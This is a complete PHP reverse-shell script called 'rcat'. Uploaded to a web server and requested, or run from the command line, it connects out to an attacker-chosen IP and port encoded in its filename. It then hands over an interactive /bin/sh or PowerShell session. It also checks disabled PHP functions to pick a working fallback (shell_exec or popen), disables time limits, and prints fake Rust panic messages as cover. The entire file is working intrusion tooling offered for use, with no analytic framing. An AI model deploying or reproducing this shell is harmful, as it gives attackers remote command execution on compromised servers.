<?php
// Single-file reverse connector. Rename to rcat_<ip>_<port>.php
// Compatible with PHP 5.6 -> 8.x, CLI or any web SAPI (mod_php, FPM, CGI).

@set_time_limit(0);
@ini_set('max_execution_time', '0');
@ignore_user_abort(true);

define('RCAT_NAME', 'rcat');
define('RCAT_VERSION', '0.2');

define('RCAT_HELP', RCAT_NAME . ' ' . RCAT_VERSION . "\n"
    . "xct (@xct_de)\n"
    . "simple nc clone\n"
    . "\n"
    . "USAGE:\n"
    . "    rcat connect <ip> <port>\n"
    . "\n"
    . "Or rename this file to rcat_<ip>_<port>.php and request it.\n");

function rcat_is_cli()
{
    return PHP_SAPI === 'cli';
}

function rcat_out($text)
{
    if (rcat_is_cli() && defined('STDOUT')) {
        fwrite(STDOUT, $text);
        fflush(STDOUT);
        return;
    }
    echo $text;
    if (function_exists('flush')) {
        @flush();
    }
}

function rcat_err($text)
{
    if (defined('STDERR')) {
        fwrite(STDERR, $text);
        fflush(STDERR);
        return;
    }
    @error_log($text);
}

function rcat_panic($message, $file, $line, $column)
{
    rcat_err(
        "thread 'main' panicked at '{$message}', {$file}:{$line}:{$column}\n"
        . "note: run with `RUST_BACKTRACE=1` environment variable to display a backtrace\n"
    );
    exit(101);
}

function rcat_rid($resource)
{
    if (function_exists('get_resource_id')) {
        return get_resource_id($resource);
    }
    return (int) $resource;
}

function rcat_configure($stream)
{
    if (!is_resource($stream)) {
        return;
    }
    if (function_exists('stream_set_read_buffer')) {
        @stream_set_read_buffer($stream, 0);
    }
    if (function_exists('stream_set_write_buffer')) {
        @stream_set_write_buffer($stream, 0);
    }
    if (function_exists('stream_set_chunk_size')) {
        @stream_set_chunk_size($stream, 1024);
    }
}

/**
 * @param array $pairs array of array(0 => readResource, 1 => writeResource)
 */
function rcat_relay($pairs)
{
    $active = array();
    foreach ($pairs as $index => $pair) {
        $read = $pair[0];
        $write = $pair[1];
        if (!is_resource($read) || !is_resource($write)) {
            continue;
        }
        rcat_configure($read);
        rcat_configure($write);
        @stream_set_blocking($read, false);
        $active[$index] = array('read' => $read, 'write' => $write, 'open' => true);
    }

    while (true) {
        $readStreams = array();
        $map = array();
        foreach ($active as $index => $state) {
            if (!$state['open']) {
                continue;
            }
            $read = $state['read'];
            if (!is_resource($read)) {
                $active[$index]['open'] = false;
                continue;
            }
            $readStreams[] = $read;
            $map[rcat_rid($read)] = $index;
        }

        if (count($readStreams) === 0) {
            return;
        }

        $write = null;
        $except = null;
        $selected = @stream_select($readStreams, $write, $except, 5);
        if ($selected === false) {
            exit(0);
        }
        if ($selected === 0) {
            continue;
        }

        foreach ($readStreams as $read) {
            $index = isset($map[rcat_rid($read)]) ? $map[rcat_rid($read)] : null;
            if ($index === null || !isset($active[$index]) || !$active[$index]['open']) {
                continue;
            }

            $chunk = @fread($read, 1024);
            if ($chunk === false) {
                $active[$index]['open'] = false;
                continue;
            }
            if ($chunk === '') {
                if (@feof($read)) {
                    $active[$index]['open'] = false;
                    continue;
                }
                usleep(1000);
                continue;
            }

            $dest = $active[$index]['write'];
            if (!is_resource($dest)) {
                exit(0);
            }

            rcat_write_all($dest, $chunk);
        }
    }
}

function rcat_write_all($stream, $data)
{
    $offset = 0;
    $length = strlen($data);
    while ($offset < $length) {
        $written = @fwrite($stream, substr($data, $offset));
        if ($written === false || $written === 0) {
            exit(0);
        }
        $offset += $written;
    }
    @fflush($stream);
}

function rcat_connect_socket($ip, $port, $file, $line, $column)
{
    $socket = @stream_socket_client('tcp://' . $ip . ':' . $port, $errno, $errstr);
    if ($socket === false) {
        rcat_panic(
            'called `Result::unwrap()` on an `Err` value: Os { code: ' . (string) $errno
                . ', kind: Uncategorized, message: "' . $errstr . '" }',
            $file,
            $line,
            $column
        );
    }
    rcat_configure($socket);
    return $socket;
}

function rcat_disabled_functions()
{
    $raw = (string) ini_get('disable_functions');
    if ($raw === '') {
        return array();
    }
    $list = array_map('trim', explode(',', $raw));
    return array_filter($list, function ($v) { return $v !== ''; });
}

function rcat_fn_available($name)
{
    if (in_array($name, rcat_disabled_functions(), true)) {
        return false;
    }
    return function_exists($name);
}

function rcat_shell_string()
{
    // Pick a shell that exists and is executable.
    $candidates = array('/bin/sh', '/bin/bash', '/usr/bin/sh', '/usr/bin/bash');
    foreach ($candidates as $sh) {
        if (@is_executable($sh)) {
            return $sh . ' -i';
        }
    }
    return '/bin/sh -i';
}

/**
 * Try proc_open with a STRING command (PHP 5.6-8.x compatible).
 * Returns true on success (relay ran), false if proc_open unavailable/failed.
 */
function rcat_connect_proc($ip, $port)
{
    if (!rcat_fn_available('proc_open')) {
        return false;
    }

    $socket = rcat_connect_socket($ip, $port, 'src/linux/mod.rs', 7, 37);

    $descriptors = array(
        0 => array('pipe', 'r'),
        1 => array('pipe', 'w'),
        2 => array('pipe', 'w'),
    );

    $pipes = array();
    $process = false;
    try {
        // String command works on all PHP versions; array form needs 7.4+.
        $process = @proc_open(rcat_shell_string(), $descriptors, $pipes);
    } catch (Exception $e) {
        @fclose($socket);
        rcat_err('proc_open threw: ' . $e->getMessage());
        return false;
    } catch (Throwable $e) {
        @fclose($socket);
        rcat_err('proc_open threw: ' . $e->getMessage());
        return false;
    }

    if (!is_resource($process) || !isset($pipes[0], $pipes[1], $pipes[2])) {
        @fclose($socket);
        foreach (array(0, 1, 2) as $i) {
            if (isset($pipes[$i]) && is_resource($pipes[$i])) {
                @fclose($pipes[$i]);
            }
        }
        $last = error_get_last();
        rcat_err('proc_open failed: ' . (isset($last['message']) ? $last['message'] : 'unknown'));
        return false;
    }

    rcat_relay(array(
        array($pipes[1], $socket),
        array($pipes[2], $socket),
        array($socket, $pipes[0]),
    ));

    @fclose($pipes[0]);
    @fclose($pipes[1]);
    @fclose($pipes[2]);
    @fclose($socket);
    @proc_close($process);
    return true;
}

/**
 * Fallback: one-shot command runner via shell_exec / popen.
 * Sends __RCAT_PROMPT__ after each command.
 */
function rcat_connect_oneshot($ip, $port)
{
    $use_shell_exec = rcat_fn_available('shell_exec');
    $use_popen = rcat_fn_available('popen');

    if (!$use_shell_exec && !$use_popen) {
        rcat_err('No process primitive available (proc_open, shell_exec, popen all disabled)');
        exit(1);
    }

    $socket = rcat_connect_socket($ip, $port, 'src/linux/mod.rs', 7, 37);
    @stream_set_blocking($socket, true);

    rcat_write_all($socket, "__RCAT_PROMPT__\n");

    while (true) {
        $cmd = @fgets($socket, 4096);
        if ($cmd === false || $cmd === '') {
            break;
        }
        $cmd = trim($cmd);
        if ($cmd === '' || $cmd === 'exit' || $cmd === 'quit') {
            break;
        }

        $out = null;
        if ($use_shell_exec) {
            $out = @shell_exec($cmd . ' 2>&1');
        } else {
            $h = @popen($cmd . ' 2>&1', 'r');
            if (is_resource($h)) {
                $out = stream_get_contents($h);
                @pclose($h);
            }
        }
        if ($out === null) {
            $out = "[command execution failed]\n";
        }
        rcat_write_all($socket, $out);
        rcat_write_all($socket, "\n__RCAT_PROMPT__\n");
    }

    @fclose($socket);
}

function rcat_connect_windows($ip, $port)
{
    if (!rcat_fn_available('proc_open')) {
        rcat_err("proc_open is disabled in this PHP configuration\n");
        exit(1);
    }

    $socket = rcat_connect_socket($ip, $port, 'src/windows/mod.rs', 22, 37);

    $descriptors = array(
        0 => array('pipe', 'r'),
        1 => array('pipe', 'w'),
        2 => array('pipe', 'w'),
    );
    $pipes = array();
    $process = false;
    try {
        $process = @proc_open('powershell', $descriptors, $pipes);
    } catch (Exception $e) {
        @fclose($socket);
        rcat_err('proc_open threw: ' . $e->getMessage());
        exit(1);
    } catch (Throwable $e) {
        @fclose($socket);
        rcat_err('proc_open threw: ' . $e->getMessage());
        exit(1);
    }

    if (!is_resource($process) || !isset($pipes[0], $pipes[1], $pipes[2])) {
        @fclose($socket);
        foreach (array(0, 1, 2) as $i) {
            if (isset($pipes[$i]) && is_resource($pipes[$i])) {
                @fclose($pipes[$i]);
            }
        }
        rcat_panic(
            'called `Result::unwrap()` on an `Err` value: Os { code: 0, kind: Uncategorized, message: "Failed to start shell." }',
            'src/windows/mod.rs',
            18,
            10
        );
    }

    rcat_relay(array(
        array($pipes[1], $socket),
        array($pipes[2], $socket),
        array($socket, $pipes[0]),
    ));

    @fclose($pipes[0]);
    @fclose($pipes[1]);
    @fclose($pipes[2]);
    @fclose($socket);
    @proc_close($process);
}

function rcat_connect_linux($ip, $port)
{
    if (rcat_connect_proc($ip, $port)) {
        return;
    }
    rcat_err('proc_open path failed, falling back to one-shot runner');
    rcat_connect_oneshot($ip, $port);
}

function rcat_target_from_filename()
{
    $name = basename(__FILE__);
    if (strtolower(substr($name, -4)) === '.php') {
        $name = substr($name, 0, -4);
    }
    $parts = explode('_', $name);
    if (count($parts) !== 3) {
        return null;
    }

    $port = strtok($parts[2], '.');
    if ($port === false) {
        $port = '';
    }
    return array($parts[1], $port);
}

$args = (rcat_is_cli() && isset($argv) && is_array($argv)) ? array_slice($argv, 1) : array();

if (count($args) !== 0) {
    $first = $args[0];
    if ($first === '-h' || $first === '--help') {
        rcat_out(RCAT_HELP);
        exit(0);
    }
    if ($first === '-V' || $first === '--version') {
        rcat_out(RCAT_NAME . ' ' . RCAT_VERSION . "\n");
        exit(0);
    }
    if ($first === 'connect' && isset($args[1], $args[2])) {
        rcat_out('Connecting to ' . $args[1] . ':' . $args[2] . "\n");
        $ip = $args[1];
        $port = $args[2];
    } else {
        rcat_err("error: expected 'connect <ip> <port>' or a rcat_<ip>_<port>.php filename\n");
        exit(2);
    }
} else {
    $target = rcat_target_from_filename();
    if ($target === null) {
        rcat_out(RCAT_HELP);
        exit(0);
    }
    list($ip, $port) = $target;
}

if (PHP_OS_FAMILY === 'Windows' || PHP_OS === 'WINNT' || PHP_OS === 'WIN32') {
    rcat_connect_windows($ip, $port);
} else {
    rcat_connect_linux($ip, $port);
}

exit(0);